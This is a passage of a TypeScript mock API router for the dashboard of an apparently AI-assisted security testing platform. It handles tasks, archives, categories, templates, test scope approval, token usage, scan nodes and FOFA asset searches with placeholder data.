    if (!archive) throw new Error("archive not found");
    return publicMockTaskArchive(archive);
  }
  if (seg[0] === "task-archives" && seg[2] === "restore" && seg.length === 3 && m === "POST") {
    const archive = mockTaskArchives.find((item) => item.id === Number(seg[1]));
    if (!archive) throw new Error("archive not found");
    mockRestoreArchive(archive);
    return publicMockTaskArchive(archive);
  }
  if (seg[0] === "task-archives" && seg.length === 2 && m === "DELETE") {
    const archive = mockTaskArchives.find((item) => item.id === Number(seg[1]));
    if (!archive) throw new Error("archive not found");
    mockDeleteArchive(archive);
    return publicMockTaskArchive(archive);
  }
  if (path === "/task-archives/restore/batch" && m === "POST") {
    const ids = bodyIDs(b.archive_ids).map(Number);
    const items = ids.map<ArchiveBatchItem>((id) => {
      const archive = mockTaskArchives.find((item) => item.id === id);
      if (!archive) return { id: String(id), archive_id: id, ok: false, queued: false, error: "archive not found" };
      try {
        mockRestoreArchive(archive);
        return { id: String(id), archive_id: id, ok: true, queued: true };
      } catch (error) {
        return { id: String(id), archive_id: id, ok: false, queued: false, error: (error as Error).message };
      }
    });
    return { items };
  }
  if (path === "/task-archives/delete/batch" && m === "POST") {
    const ids = bodyIDs(b.archive_ids).map(Number);
    const items = ids.map<ArchiveBatchItem>((id) => {
      const archive = mockTaskArchives.find((item) => item.id === id);
      if (!archive) return { id: String(id), archive_id: id, ok: false, queued: false, error: "archive not found" };
      try {
        mockDeleteArchive(archive);
        return { id: String(id), archive_id: id, ok: true, queued: true };
      } catch (error) {
        return { id: String(id), archive_id: id, ok: false, queued: false, error: (error as Error).message };
      }
    });
    return { items };
  }
  if (path === "/tasks/archive/batch" && m === "POST") {
    const requested = bodyIDs(b.task_ids);
    const selected = new Set(requested);
    const ordered: string[] = [];
    const visiting = new Set<string>();
    const visited = new Set<string>();
    const visit = (id: string) => {
      if (visited.has(id) || visiting.has(id)) return;
      visiting.add(id);
      for (const candidate of mockTasks) {
        if (!selected.has(candidate.id) || !(candidate.source_task_ids ?? []).map(String).includes(id)) continue;
        visit(candidate.id);
      }
      visiting.delete(id);
      visited.add(id);
      ordered.push(id);
    };
    for (const id of requested) visit(id);
    const byID = new Map<string, ArchiveBatchItem>();
    for (const id of ordered) {
      try {
        const archive = mockArchiveTask(id);
        byID.set(id, { id, archive_id: archive.id, ok: true, queued: true });
      } catch (error) {
        byID.set(id, { id, ok: false, queued: false, error: (error as Error).message });
      }
    }
    return { items: requested.map((id) => byID.get(id) ?? { id, ok: false, queued: false, error: "task not found" }) };
  }
  if (seg[0] === "tasks" && seg[2] === "archive" && seg.length === 3 && m === "POST") {
    return publicMockTaskArchive(mockArchiveTask(seg[1]));
  }

  // ── tasks ──
  if (path === "/tasks" && m === "GET") {
    sortMockTasks();
    return { tasks: mockTasks.map(publicMockTask), active: mockActiveTask };
  }
  if (path === "/tasks" && m === "POST") {
    let suffix = 1;
    while (mockTasks.some((item) => item.id === `t-new-${suffix}`)) suffix++;
    const id = `t-new-${suffix}`;
    const now = new Date();
    const name = String(b.name ?? "");
    const description = String(b.description ?? "New task");
    const goal = String(b.goal ?? "");
    const profileIDs = [...((b.llm_profile_ids as number[] | undefined) ?? [])];
    const sourceTaskIDs = [...((b.source_task_ids as string[] | undefined) ?? [])];
    const companyIDs = [...new Set((b.company_ids as number[] | undefined) ?? [])];
    if (companyIDs.some((companyID) => !mockCompanies.some((company) => company.id === companyID))) {
      throw new Error("linked company not found or invalid");
    }
    const categoryAssignment = mockResolveTaskCategoryAssignment(
      b.category_mode,
      b.category_id,
      name,
      description,
      goal,
    );
    const category = categoryAssignment.category;
    const requestedTargetGate = typeof b.target_gate === "boolean" ? b.target_gate : undefined;
    const hasScope = companyIDs.length > 0 || (Array.isArray(b.intercept_rules) && b.intercept_rules.length > 0);
    const created: Task & { target_gate_opt_out?: boolean } = {
      id,
      name,
      category_id: category?.id,
      category_name: category?.name,
      category_source: categoryAssignment.source,
      category_confidence: categoryAssignment.confidence,
      category_reason: categoryAssignment.reason,
      category_classifier_version: categoryAssignment.classifierVersion,
      category_classified_at: categoryAssignment.classifiedAt,
      description,
      goal,
      status: "created",
      target_gate: requestedTargetGate ?? hasScope,
      target_gate_opt_out: requestedTargetGate === false,
      created_at: now.toISOString(),
      created_unix: Math.floor(now.getTime() / 1000),
      paused: false,
      active: true,
      in_flight: 0,
      findings: { critical: 0, high: 0, medium: 0, low: 0 },
      stalled: false,
      goals_total: 0,
      goals_met: 0,
      engine_mode: "idle",
      tokens: { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
      llm_profile_id: profileIDs[0],
      llm_profile_ids: profileIDs,
      llm_rotate: b.llm_rotate === true,
      active_llm_profile_id: profileIDs[0],
      llm_failover_state: profileIDs.length ? "ready" : "default",
      source_task_ids: sourceTaskIDs,
      company_ids: companyIDs,
    };
    const numericTaskID = nextMockTaskAssetID++;
    mockTaskAssetIDs.set(id, numericTaskID);
    const selectedCompanies = new Set(companyIDs);
    for (const asset of mockAssets) {
      if (asset.company_id === undefined || !selectedCompanies.has(asset.company_id)) continue;
      if (!asset.task_ids.includes(numericTaskID)) asset.task_ids.push(numericTaskID);
      const company = mockCompanies.find((candidate) => candidate.id === asset.company_id);
      setMockTaskAssetSource(id, asset.id, {
        task_source: "company",
        task_source_summary: `Company linked at task creation: ${company?.name ?? `#${asset.company_id}`}`,
        task_source_node_id: undefined,
      });
    }
    for (const item of mockTasks) item.active = false;
    mockTasks.unshift(created);
    mockActiveTask = id;
    return created;
  }
  if (path === "/task-categories" && m === "GET") return { categories: mockTaskCategorySnapshot() };
  if (path === "/task-categories" && m === "POST") {
    const name = normalizedMockTaskCategoryName(b.name);
    if (mockTaskCategories.some((category) => category.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("category name already exists");
    }
    const now = new Date().toISOString();
    const category: TaskCategory = {
      id: mockTaskCategories.reduce((maximum, item) => Math.max(maximum, item.id), 0) + 1,
      name,
      is_system: false,
      sort_order: 0,
      task_count: 0,
      created_at: now,
      updated_at: now,
    };
    mockTaskCategories.push(category);
    return category;
  }
  if (seg[0] === "task-categories" && seg.length === 2 && m === "PATCH") {
    const category = mockTaskCategories.find((item) => item.id === Number(seg[1]));
    if (!category) throw new Error("task category not found");
    const name = normalizedMockTaskCategoryName(b.name);
    if (mockTaskCategories.some((item) => item.id !== category.id && item.name.toLowerCase() === name.toLowerCase())) {
      throw new Error("category name already exists");
    }
    category.name = name;
    category.updated_at = new Date().toISOString();
    for (const task of mockTasks) {
      if (task.category_id === category.id) task.category_name = name;
    }
    return { ...category, task_count: mockTasks.filter((task) => task.category_id === category.id).length };
  }
  if (seg[0] === "task-categories" && seg.length === 2 && m === "DELETE") {
    const categoryID = Number(seg[1]);
    const index = mockTaskCategories.findIndex((item) => item.id === categoryID);
    if (index < 0) throw new Error("task category not found");
    if (mockTaskCategories[index].is_system) throw new Error("system task category cannot be deleted");
    mockTaskCategories.splice(index, 1);
    for (const task of mockTasks) {
      if (task.category_id !== categoryID) continue;
      mockSetTaskCategoryFields(task, undefined);
    }
    return { deleted: categoryID };
  }
  if (path === "/tasks/category/batch" && m === "POST") {
    const requested = Array.isArray(b.task_ids) ? b.task_ids.map(String) : [];
    const taskIDs = [...new Set(requested)];
    if (taskIDs.length === 0 || taskIDs.length > 100) throw new Error("task_ids must contain 1-100 items");
    const categoryID = mockParseCategoryIDField(b);
    if (categoryID !== null && (!Number.isInteger(categoryID) || categoryID <= 0)) {
      throw new Error("invalid task category id");
    }
    const category = categoryID === null ? undefined : mockTaskCategories.find((item) => item.id === categoryID);
    if (categoryID !== null && !category) throw new Error("task category not found");
    const items = taskIDs.map((id) => {
      const task = mockTasks.find((item) => item.id === id);
      if (!task) return { id, ok: false, error: "task not found" };
      mockSetTaskCategoryFields(task, category);
      return { id, ok: true };
    });
    return {
      items,
      category: category ? mockTaskCategorySnapshot().find((item) => item.id === category.id) : null,
    };
  }
  if (seg[0] === "tasks" && seg[2] === "category" && seg.length === 3 && m === "PATCH") {
    const task = mockTasks.find((item) => item.id === seg[1]);
    if (!task) throw new Error("task not found");
    const categoryID = mockParseCategoryIDField(b);
    const category = categoryID === null ? undefined : mockTaskCategories.find((item) => item.id === categoryID);
    if (categoryID !== null && !category) throw new Error("task category not found");
    mockSetTaskCategoryFields(task, category);
    return task;
  }
  if (path === "/task-templates" && m === "GET") return { templates: mockTaskTemplates };
  if (path === "/task-templates" && m === "POST") {
    const now = new Date().toISOString();
    const name = normalizedTemplateName(b.name);
    const description = String(b.description ?? "").trim();
    const goal = String(b.goal ?? "").trim();
    if (!name || !description || !goal) throw new Error("fill in the template name, description and goal");
    if (
      mockTaskTemplates.some((template) => normalizedTemplateName(template.name).toLowerCase() === name.toLowerCase())
    ) {
      throw new Error("template name already exists");
    }
    const nextID = mockTaskTemplates.reduce((max, template) => Math.max(max, template.id), 0) + 1;
    const created: TaskTemplate = {
      id: nextID,
      name,
      description,
      goal,
      created_at: now,
      updated_at: now,
    };
    mockTaskTemplates.unshift(created);
    return created;
  }
  if (seg[0] === "task-templates" && seg.length === 2 && m === "PATCH") {
    const template = mockTaskTemplates.find((item) => item.id === Number(seg[1]));
    if (!template) return {};
    const name = typeof b.name === "string" ? normalizedTemplateName(b.name) : template.name;
    const description = typeof b.description === "string" ? b.description.trim() : template.description;
    const goal = typeof b.goal === "string" ? b.goal.trim() : template.goal;
    if (!name || !description || !goal) throw new Error("fill in the template name, description and goal");
    if (
      mockTaskTemplates.some(
        (item) => item.id !== template.id && normalizedTemplateName(item.name).toLowerCase() === name.toLowerCase(),
      )
    ) {
      throw new Error("template name already exists");
    }
    template.name = name;
    template.description = description;
    template.goal = goal;
    template.updated_at = new Date().toISOString();
    mockTaskTemplates.sort((a, b) => b.updated_at.localeCompare(a.updated_at) || b.id - a.id);
    return template;
  }
  if (seg[0] === "task-templates" && seg.length === 2 && m === "DELETE") {
    const id = Number(seg[1]);
    const index = mockTaskTemplates.findIndex((item) => item.id === id);
    if (index >= 0) mockTaskTemplates.splice(index, 1);
    return { deleted: id };
  }
  if (seg[0] === "tasks" && seg.length === 2 && m === "GET") {
    const task = mockTasks.find((item) => item.id === seg[1]);
    if (!task) throw new Error("task not found");
    return publicMockTask(task);
  }
  if (seg[0] === "tasks" && seg.length === 2 && m === "PATCH") {
    const task = mockTasks.find((item) => item.id === seg[1]);
    if (!task) throw new Error("task not found");
    if (typeof b.name === "string") task.name = b.name.trim();
    if (typeof b.target_gate === "boolean") {
      task.target_gate = b.target_gate;
      task.target_gate_opt_out = !b.target_gate;
    }
    if (typeof b.pinned === "boolean") {
      task.pinned = b.pinned;
      task.pinned_at = b.pinned ? (task.pinned_at ?? new Date().toISOString()) : null;
    }
    sortMockTasks();
    return structuredClone(task);
  }
  if (seg[0] === "tasks" && seg.length === 2 && m === "DELETE") {
    const id = seg[1];
    const numericTaskID = mockTaskAssetID(id);
    const index = mockTasks.findIndex((item) => item.id === id);
    if (index >= 0) mockTasks.splice(index, 1);
    mockTaskAssetIDs.delete(id);
    deleteMockTaskAssetSources(id);
    if (numericTaskID !== undefined) {
      for (const asset of mockAssets) asset.task_ids = asset.task_ids.filter((taskID) => taskID !== numericTaskID);
    }

    let findingsDeleted = 0;
    if (b.delete_findings) {
      for (let i = mockFindings.length - 1; i >= 0; i--) {
        if (mockFindings[i].task_id !== id) continue;
        mockFindings.splice(i, 1);
        findingsDeleted++;
      }
    } else {
      // PostgreSQL uses ON DELETE SET NULL for retained findings. Keep the mock
      // grouped view consistent by moving them into the unassigned/deleted bucket.
      for (const finding of mockFindings) {
        if (finding.task_id !== id) continue;
        finding.task_id = undefined;
        finding.task_description = "";
      }
    }

    let llmRecordsDeleted = 0;
    if (b.delete_llm_records) {
      for (let i = mockLLMRecords.length - 1; i >= 0; i--) {
        if (mockLLMRecords[i].task_id !== id) continue;
        mockLLMRecords.splice(i, 1);
        llmRecordsDeleted++;
      }
    }

    if (mockActiveTask === id) {
      const nextActive = mockTasks[0]?.id ?? "";
      mockActiveTask = nextActive;
      for (const item of mockTasks) item.active = item.id === nextActive;
    }
    return {
      deleted: id,
      assets_deleted: b.delete_assets ? 1 : 0,
      assets_detached: 0,
      traffic_deleted: b.delete_traffic ? 1 : 0,
      files_deleted: Boolean(b.delete_files),
      findings_deleted: findingsDeleted,
      llm_records_deleted: llmRecordsDeleted,
    };
  }
  if (seg[0] === "tasks" && seg[2] === "llm" && m === "PUT") {
    const ids = [...((b.llm_profile_ids as number[] | undefined) ?? [])];
    const activeID = typeof b.active_llm_profile_id === "number" ? b.active_llm_profile_id : ids[0];
    const target = mockTasks.find((item) => item.id === seg[1]);
    if (target) {
      target.llm_profile_ids = ids;
      if (typeof b.llm_rotate === "boolean") target.llm_rotate = b.llm_rotate;
      target.llm_profile_id = ids[0];
      target.active_llm_profile_id = activeID;
      target.llm_failover_state = ids.length ? "ready" : "default";
      target.llm_failover_reason = undefined;
    }
    return {
      id: seg[1],
      llm_profile_ids: ids,
      active_llm_profile_id: activeID,
      llm_failover_state: ids.length ? "ready" : "default",
      reopened_intents: 0,
    };
  }
  if (seg[0] === "tasks" && seg[2] === "llm" && seg[3] === "resolution" && m === "GET") {
    const task = mockTasks.find((item) => item.id === seg[1]);
    if (!task) throw new Error("task not found");
    return {
      mainagent: mockRoleResolution(task, "mainagent"),
      planner: mockRoleResolution(task, "planner"),
      worker: mockRoleResolution(task, "worker"),
    };
  }
  if (path === "/tasks/control/batch" && m === "POST") {
    const action = b.action === "resume" ? "resume" : "pause";
    return { items: bodyIDs(b.task_ids).map((id) => controlMockTask(id, action)) };
  }
  if (seg[0] === "tasks" && seg[2] === "intents" && seg[4] === "control" && m === "POST") {
    const id = seg[3];
    if (b.action === "cancel") {
      const index = mockIntents.findIndex((item) => item.id === id);
      const intent = mockIntents[index];
      if (
        !intent ||
        intent.inherited ||
        (intent.state !== "running" && intent.state !== "paused" && intent.state !== "open")
      ) {
        throw new Error("Worker state has changed");
      }
      const numId = Number(id.replace(/\D/g, "")) || 0;
      if (b.mode === "hard") {
        // Hard delete: remove from the list and return the cascading delete count.
        mockIntents.splice(index, 1);
        return {
          id: numId,
          state: "",
          deleted: {
            intents: 1,
            facts: 1,
            findings: 1,
            activities: mockActivity.filter((item) => item.intent_id === id).length,
          },
        };
      }
      // Soft delete (default): set deleted + record the delete reason, keep the node.
      intent.state = "deleted";
      intent.delete_reason = String(b.reason ?? "");
      return { id: numId, state: "deleted" };
    }
    const action = b.action === "resume" ? "resume" : "pause";
    const result = controlMockIntent(id, action);
    if (!result.ok) throw new Error(result.error ?? "Worker state has changed");
    return { id: Number(id.replace(/\D/g, "")) || 0, state: result.state };
  }
  if (seg[0] === "tasks" && seg[2] === "intents" && seg[4] === "messages" && m === "POST") {
    const id = seg[3];
    const result = sendMockWorkerMessage(id, String(b.message ?? ""), String(b.request_id ?? ""));
    if (!result.ok) throw new Error(result.error ?? "Worker state has changed");
    return {
      id: Number(id.replace(/\D/g, "")) || 0,
      state: result.state ?? "running",
      accepted: true,
      request_id: result.requestId ?? "",
    };
  }
  if (seg[0] === "tasks" && seg.length === 3 && seg[2] === "control" && m === "POST") {
    const action = b.action === "resume" ? "resume" : "pause";
    const result = controlMockTask(seg[1], action);
    if (!result.ok) throw new Error(result.error ?? "task state has changed");
    const task = mockTasks.find((item) => item.id === seg[1]);
    return { id: seg[1], paused: Boolean(task?.paused), queued: Boolean(task?.queued), status: task?.status ?? "" };
  }
  if (seg[0] === "tasks" && seg[2] === "chat" && seg[3] === "status") return { running: false };
  if (seg[0] === "tasks" && seg[2] === "chat" && seg[3] === "stop") return { status: "stopped" };
  if (path === "/active") {
    const id = String(b.id ?? mockActiveTask);
    if (mockTasks.some((item) => item.id === id)) {
      mockActiveTask = id;
      for (const item of mockTasks) item.active = item.id === id;
    }
    return { active: mockActiveTask };
  }

  // ── Coverage / coverage graph / asset links (per task) ──
  if (seg[0] === "tasks" && seg[2] === "coverage" && seg.length === 3) return D.coverage;
  if (seg[0] === "tasks" && seg[2] === "coverage-graph") return D.coverageGraph;
  if (seg[0] === "tasks" && seg[2] === "asset-refs") return D.assetRefsFor(Number(q.get("asset_id") ?? 0));

  // ── Task test scope (add/remove/query) ──
  if (seg[0] === "tasks" && seg[2] === "scope" && seg.length === 3 && m === "GET") {
    return { scope: mockTaskScopes.get(seg[1]) ?? [] };
  }
  if (seg[0] === "tasks" && seg[2] === "scope" && seg.length === 3 && m === "POST") {
    const current = mockTaskScopes.get(seg[1]) ?? [];
    const kind = String(b.kind ?? "") as TaskScopeRow["kind"];
    const value = String(b.value ?? "").trim();
    const row: TaskScopeRow = {
      id: Date.now(),
      task_id: mockTaskAssetID(seg[1]) ?? Number(seg[1]),
      kind,
      source: "manual",
      approved_by_operator: true,
      approved_by: "mock-operator",
      approved_at: new Date().toISOString(),
    };
    if (kind === "root_domain" || kind === "subdomain") row.domain = value;
    else if (kind === "ip" || kind === "cidr") row.net = value;
    else row.value = value;
    // Approving an existing coverage row promotes it in place, matching the
    // backend's ON CONFLICT behavior instead of adding a duplicate.
    const sameScope = (r: TaskScopeRow) => {
      if (kind === "root_domain" || kind === "subdomain") return r.kind === kind && r.domain === row.domain;
      if (kind === "ip" || kind === "cidr") return r.kind === kind && r.net === row.net;
      return r.kind === kind && r.value === row.value;
    };
    const existing = current.find(sameScope);
    if (existing) {
      existing.approved_by_operator = true;
      existing.expanded = false;
      existing.approved_by = "mock-operator";
      existing.approved_at = new Date().toISOString();
      return existing;
    }
    mockTaskScopes.set(seg[1], [...current, row]);
    return row;
  }
  if (seg[0] === "tasks" && seg[2] === "scope" && seg.length === 4 && m === "DELETE") {
    const id = Number(seg[3]);
    mockTaskScopes.set(
      seg[1],
      (mockTaskScopes.get(seg[1]) ?? []).filter((row) => row.id !== id),
    );
    return { ok: true };
  }

  // ── Global llm_usage aggregation (new dashboard view, demo) ──
  if (path === "/tokens/usage") {
    const days = 30;
    const weights = Array.from({ length: days }, (_, i) => i + 1);
    const weightSum = weights.reduce((sum, w) => sum + w, 0);
    const now = new Date();
    const daily = weights.map((weight, i) => {
      const date = new Date(Date.UTC(now.getUTCFullYear(), now.getUTCMonth(), now.getUTCDate() - (days - 1 - i)));
      return {
        profile_name: "default",
        date: date.toISOString().slice(0, 10),
        calls: Math.round(60 * weight),
        tasks: 4,
        input_tokens: Math.round((1_570_000 * weight) / weightSum),
        output_tokens: Math.round((110_000 * weight) / weightSum),
        cache_read_tokens: Math.round((1_120_000 * weight) / weightSum),
        cache_write_tokens: Math.round((140_000 * weight) / weightSum),
      };
    });
    return {
      price_currency: "EUR",
      by_profile: [
        {
          profile_name: "default",
          calls: 60,
          tasks: 4,
          input_tokens: 1570000,
          output_tokens: 110000,
          cache_read_tokens: 1120000,
          cache_write_tokens: 140000,
          cost: 3.65,
        },
      ],
      daily,
    };
  }

  // ── Token usage by model (demo: one sample) ──
  if (path === "/llm/records/by-model")
    return {
      models: [
        {
          model: "claude-opus-4-6",
          calls: 42,
          input_tokens: 1250000,
          output_tokens: 86000,
          cache_read_tokens: 940000,
          cache_write_tokens: 120000,
        },
        {
          model: "claude-haiku-4-5",
          calls: 18,
          input_tokens: 320000,
          output_tokens: 24000,
          cache_read_tokens: 180000,
          cache_write_tokens: 20000,
        },
      ],
    };

  // ── scan plane (jobs / nodes / workflows / schedules / fingerprints / page monitors) ──
  if (path === "/scan/jobs" && m === "GET") {
    const status = q.get("status") ?? "";
    const origin = q.get("origin") ?? "";
    const targetSource = q.get("target_source") ?? "";
    const placement = q.get("node_placement") ?? "";
    const companyID = Number(q.get("company_id") ?? 0);
    const scheduleID = Number(q.get("schedule_id") ?? 0);
    const taskID = Number(q.get("task_id") ?? 0);
    const limit = Math.min(200, Math.max(1, Number(q.get("limit") ?? 50)));
    const offset = Math.max(0, Number(q.get("offset") ?? 0));
    const jobs = D.scanJobs.filter((job) => {
      if (status && job.status !== status) return false;
      if (origin && job.origin !== origin) return false;
      if (targetSource && job.target_source !== targetSource) return false;
      if (placement && job.node_placement !== placement) return false;
      if (companyID > 0 && job.company_id !== companyID) return false;
      if (scheduleID > 0 && job.schedule_id !== scheduleID) return false;
      if (taskID > 0 && job.task_id !== taskID) return false;
      return true;
    });
    return {
      jobs: jobs.slice(offset, offset + limit),
      count: jobs.slice(offset, offset + limit).length,
      total: jobs.length,
      progress: D.scanJobProgress,
    };
  }
  if (seg[0] === "scan" && seg[1] === "jobs" && seg.length === 3 && m === "GET") {
    const job = D.scanJobs.find((candidate) => candidate.id === Number(seg[2]));
    if (!job) throw new Error("scan job not found");
    return { job, steps: [], work_items: [] };
  }
  if (seg[0] === "scan" && seg[1] === "jobs" && seg[3] === "steps") {
    return { steps: [] };
  }
  if (seg[0] === "scan" && seg[1] === "jobs" && seg[3] === "work-items") {
    return { work_items: [] };
  }
  if (seg[0] === "scan" && seg[1] === "jobs" && seg[3] === "observations") {
    return { observations: [], count: 0, total: 0 };
  }
  if (seg[0] === "scan" && seg[1] === "jobs" && seg[3] === "candidates") {
    return { candidates: [], count: 0 };
  }
  if (seg[0] === "scan" && seg[1] === "jobs" && seg[3] === "artifacts") {
    return { artifacts: [], count: 0 };
  }
  if (path === "/scan/templates" && m === "GET") {
    return { templates: D.scanProfiles, count: D.scanProfiles.length };
  }
  if (path === "/scan/engine-packs" && m === "GET") {
    return { engine_packs: D.scanEnginePacks, count: D.scanEnginePacks.length };
  }
  if (path === "/scan/schedules" && m === "GET") {
    const companyID = Number(q.get("company_id") ?? 0);
    const schedules = D.scanSchedules.filter((schedule) => companyID <= 0 || schedule.company_id === companyID);
    return { schedules, count: schedules.length };
  }
  if (seg[0] === "scan" && seg[1] === "schedules" && seg.length === 3 && m === "GET") {
    const schedule = D.scanSchedules.find((candidate) => candidate.id === Number(seg[2]));
    if (!schedule) throw new Error("scan schedule not found");
    return { schedule };
  }
  if (seg[0] === "scan" && seg[1] === "schedules" && seg[3] === "runs") {
    return { runs: [], count: 0 };
  }
  if (path === "/scan/nodes" && m === "GET") {
    const nodes = D.scanNodes;
    return {
      nodes,
      count: nodes.length,
      stats: {
        nodes: nodes.length,
        online: nodes.filter((node) => node.status === "online").length,
        active_leases: nodes.filter((node) => node.status === "online").reduce((sum, node) => sum + 1, 0),
        running_runs: D.scanJobs.filter((job) => job.status === "running").length,
      },
    };
  }
  if (path === "/scan/nodes/install-context" && m === "GET") {
    return {
      base_url: "https://suncrow.example.com",
      source: "env",
      secure: true,
      private: false,
      insecure_override: false,
      engine_image: "ghcr.io/lcustiecho/suncrow-scan-engine",
      engine_digest: `sha256:${"a".repeat(64)}`,
      engine_pinned: true,
      remote_allowed: true,
      warnings: [],
    };
  }
  if (seg[0] === "scan" && seg[1] === "nodes" && seg.length === 3 && m === "GET") {
    const node = D.scanNodes.find((candidate) => candidate.id === Number(seg[2]));
    if (!node) throw new Error("scan node not found");
    return { node, events: [] };
  }
  if (seg[0] === "scan" && seg[1] === "nodes" && seg[3] === "events") {
    return { events: [], count: 0 };
  }
  if (seg[0] === "scan" && seg[1] === "nodes" && seg[3] === "commands" && m === "GET") {
    const commands = mockNodeCommands.get(Number(seg[2])) ?? [];
    return { commands, count: commands.length };
  }
  if (seg[0] === "scan" && seg[1] === "nodes" && seg[3] === "upgrade" && m === "POST") {
    const node = D.scanNodes.find((candidate) => candidate.id === Number(seg[2]));
    if (!node) throw new Error("scan node not found");
    const now = new Date().toISOString();
    const command: ScanNodeCommand = {
      id: 7001 + (mockNodeCommands.get(node.id)?.length ?? 0),
      node_id: node.id,
      kind: "upgrade",
      target_version: String(b.target_version ?? node.health?.expected_version ?? ""),
      image: String(b.image ?? "ghcr.io/lcustiecho/suncrow-scan-engine"),
      image_digest: String(b.image_digest ?? `sha256:${"0".repeat(64)}`),
      status: "pending",
      requested_by: "operator",
      error: "",
      created_at: now,
    };
    mockNodeCommands.set(node.id, [command, ...(mockNodeCommands.get(node.id) ?? [])]);
    const updated = { ...node, desired_state: "draining" as const, last_command: command };
    return { node: updated, command, created: true };
  }
  if (path === "/scan/node-registration-tokens" && m === "GET") {
    return { tokens: D.scanRegistrationTokens, count: D.scanRegistrationTokens.length };
  }
  if (path === "/scan/fingerprints" && m === "GET") {
    return { rules: D.fingerprintRules };
  }
  if (path === "/scan/content" && m === "GET") {
    const kind = q.get("kind");
    const content = D.scanContent.filter((item) => !kind || item.kind === kind);
    return { content, count: content.length };
  }
  if (path === "/page-monitors" && m === "GET") {
    const companyID = Number(q.get("company_id") ?? 0);
    const monitors = D.pageMonitors.filter((monitor) => companyID <= 0 || monitor.company_id === companyID);
    return { monitors, count: monitors.length };
  }
  if (seg[0] === "page-monitors" && seg.length === 2 && m === "GET") {
    const monitor = D.pageMonitors.find((candidate) => candidate.id === Number(seg[1]));
    if (!monitor) throw new Error("page monitor not found");
    return { monitor };
  }
  if (path === "/proxy/coverage" && m === "GET") {
    return {
      summary: { covered: 46, gaps: 5, unverified: 2, overreach: 1 },
      authorizations: 3,
      items: [
        {
          company_id: 1,
          company_name: "Acme Corp",
          scope: "acme.com",
          port: 443,
          nodes: ["proxy-us-east"],
          status: "covered",
          last_verified_at: "2026-12-09T04:40:00Z",
        },
        {
          company_id: 2,
          company_name: "Globex Labs",
          scope: "globex.dev",
          port: 443,
          nodes: ["proxy-eu-central"],
          status: "covered",
          last_verified_at: "2026-12-09T05:05:00Z",
        },
        {
          company_id: 3,
          company_name: "Initech Cloud",
          scope: "auth.initech.cloud",
          port: 443,
          nodes: [],
          status: "gap",
        },
      ],
      note: "Coverage is based on the latest reachability probes.",
    };
  }

  // ── FOFA asset source ──
  if (path === "/asset-sources/fofa/status" && m === "GET") return D.fofaConfig;
  if (path === "/asset-sources/fofa/config" && m === "PUT") return { ...D.fofaConfig, ...b };
  if (path === "/asset-sources/fofa/test" && m === "POST") {
    return { ok: true, info: D.fofaConfig.last_info };
  }
  if (path === "/asset-sources/fofa/accounts" && m === "GET") {
    return { accounts: D.fofaAccounts, count: D.fofaAccounts.length };
  }
  if (seg[0] === "asset-sources" && seg[1] === "fofa" && seg[2] === "accounts" && seg.length === 3 && m === "POST") {
    return {
      account: {
        ...D.fofaAccounts[0],
        id: Math.max(...D.fofaAccounts.map((account) => account.id)) + 1,
        ...b,
      },
    };
  }
  if (seg[0] === "asset-sources" && seg[2] === "accounts" && seg.length === 4 && m === "PUT") {
    const account = D.fofaAccounts.find((candidate) => candidate.id === Number(seg[3]));
    return { account: { ...(account ?? D.fofaAccounts[0]), ...b } };
  }
  if (seg[0] === "asset-sources" && seg[2] === "accounts" && seg[4] === "test") {
    const account = D.fofaAccounts.find((candidate) => candidate.id === Number(seg[3]));
    return { ok: true, info: account?.last_info ?? D.fofaConfig.last_info };
  }
  if (path === "/asset-sources/fofa/queries" && m === "GET") {
    const companyID = Number(q.get("company_id") ?? 0);
    const queries = D.fofaQueries.filter((item) => companyID <= 0 || item.company_id === companyID);
    return { queries, count: queries.length };
  }
  if (path === "/asset-sources/fofa/queries" && m === "POST") {
    return {
      query: { ...D.fofaQueries[0], id: Math.max(...D.fofaQueries.map((item) => item.id)) + 1, ...b },
    };
  }
  if (path === "/asset-sources/fofa/refresh-plans" && m === "GET") {
    const companyID = Number(q.get("company_id") ?? 0);
    const plans = D.fofaRefreshPlans.filter((plan) => companyID <= 0 || plan.company_id === companyID);
    return { plans, count: plans.length };
  }
  if (path === "/asset-sources/fofa/refresh-plans" && m === "POST") {
    return {
      plan: {
        ...D.fofaRefreshPlans[0],
        id: Math.max(...D.fofaRefreshPlans.map((plan) => plan.id)) + 1,
        ...b,
      },
    };
  }
  if (seg[0] === "asset-sources" && seg[2] === "refresh-plans" && seg[4] === "run-now") {
    const plan = D.fofaRefreshPlans.find((candidate) => candidate.id === Number(seg[3])) ?? D.fofaRefreshPlans[0];
    const run = D.fofaRuns[0];
    const items = D.fofaRunItems.filter((item) => item.run_id === run.id);
    return {
      run: { ...run, origin: "refresh-plan", refresh_plan_id: plan.id },
      items,
      count: items.length,
      stored: items.length,
      total: items.length,
      pages_fetched: 1,
      cached_pages: 0,
      api_queries: 1,
      truncated: false,
      import: null,
      diff: { added: plan.last_added_count, removed: plan.last_removed_count, changed: plan.last_changed_count },
    };
  }
  if (path === "/asset-sources/fofa/runs" && m === "GET") {
    const companyID = Number(q.get("company_id") ?? 0);
    const runs = D.fofaRuns.filter((run) => companyID <= 0 || run.company_id === companyID);
    return { runs, count: runs.length };
  }
  if (seg[0] === "asset-sources" && seg[2] === "runs" && seg.length === 4 && m === "GET") {
    const run = D.fofaRuns.find((candidate) => candidate.id === Number(seg[3]));
    if (!run) throw new Error("FOFA run not found");
    return { run };
  }
  if (seg[0] === "asset-sources" && seg[2] === "runs" && seg[4] === "items") {
    const runID = Number(seg[3]);
    const items = D.fofaRunItems.filter((item) => item.run_id === runID);
    return { items, count: items.length, total: items.length };
  }
  if (path === "/asset-sources/fofa/search" && m === "POST") {
    const query = String(b.query ?? "");
    const items = mockFofaQueryItems(query);
    const acme = query.toLowerCase().includes("acme.com");
    return {
      run: {
        ...D.fofaRuns[0],
        ...(acme ? { id: 504, company_id: Number(b.company_id ?? 1) } : {}),
        query,
        origin: "search",
        status: "succeeded",
        total: items.length,
        returned_count: items.length,
        imported_count: 0,
        skipped_count: 0,
        cache_hit: false,
        cached_page_count: 0,
      },
      items,
      count: items.length,
      stored: items.length,
      total: items.length,
      page: 1,
      size: 100,
      pages_fetched: 1,
      cached_pages: 0,
      api_queries: 1,
    };
  }
  if (path === "/asset-sources/fofa/sync" && m === "POST") {
    const companyID = Number(b.company_id ?? 2);
    const query = String(b.query ?? "");
    const items = mockFofaQueryItems(query);
    return {
      run: {
        ...D.fofaRuns[0],
